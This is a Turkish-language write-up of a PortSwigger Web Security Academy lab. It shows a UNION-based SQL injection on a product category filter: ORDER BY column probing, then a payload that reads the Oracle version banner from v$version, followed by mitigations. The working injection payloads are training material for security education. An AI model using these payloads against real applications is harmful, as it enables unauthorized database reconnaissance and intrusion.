# SQL Injection: Database Type ve Version Çekme (Oracle)
**Platform:** PortSwigger Web Security Academy | **Zorluk:** Practitioner

## Özet
Ürün kategorisi filtresindeki `category` parametresi üzerinden UNION attack ile Oracle veritabanının version bilgisi (`v$version`) başarıyla çekildi.

## Zafiyet ve Tespit
Kategori filtresi isteğini Burp Suite Repeater'a gönderdim (`GET /filter?category=Food+%26+Drink`). Arka plandaki sorgunun şuna benzediğini varsaydım:

SELECT * FROM products WHERE category = 'Food & Drink' AND released = 1

Önce dönen kolon sayısını `ORDER BY` ile test ettim:
'+ORDER+BY+1--
'+ORDER+BY+2--
'+ORDER+BY+3--

`ORDER BY 2` başarılı, `ORDER BY 3` hata verdi, sorgu 2 kolon döndürüyor.

Ardından iki kolonun da text veri kabul ettiğini doğruladım:
'+UNION+SELECT+'abc','def'+FROM+dual--

Response'da "abc" değeri göründü, her iki kolon da string tipinde.

## Payload
'+UNION+SELECT+BANNER,+NULL+FROM+v$version--

- `UNION SELECT` ile orijinal sorguya ikinci bir sorgu eklendi.
- `v$version` tablosundaki `BANNER` sütunu, Oracle'ın sürüm bilgisini (ör. "Oracle Database 11g Express Edition Release 11.2.0.2.0") tutuyor.
- İkinci kolon için `NULL` kullanıldı çünkü tek bir kolonda anlamlı veri yeterliydi.
- `--` ile orijinal sorgunun geri kalanı (`AND released = 1`) yorum satırına alındı.

Sonuç olarak response'ta şu veri elde edildi:
Oracle Database 11g Express Edition Release 11.2.0.2.0 - 64bit Production

## Etki ve Önlem
**Etki:** Saldırgan, veritabanı türünü ve sürümünü öğrenerek o sürüme özgü bilinen zafiyetleri (CVE'ler) hedefleyebilir; bu bilgi daha ileri saldırılar için keşif (recon) aşamasını kolaylaştırır.
**Önlem:** Parametreli sorgu kullanmak, hata mesajlarının detaylarını kullanıcıya göstermemek, veritabanı sürüm bilgisine erişimi kısıtlamak.
**Araçlar:** Burp Suite (Proxy, Repeater)
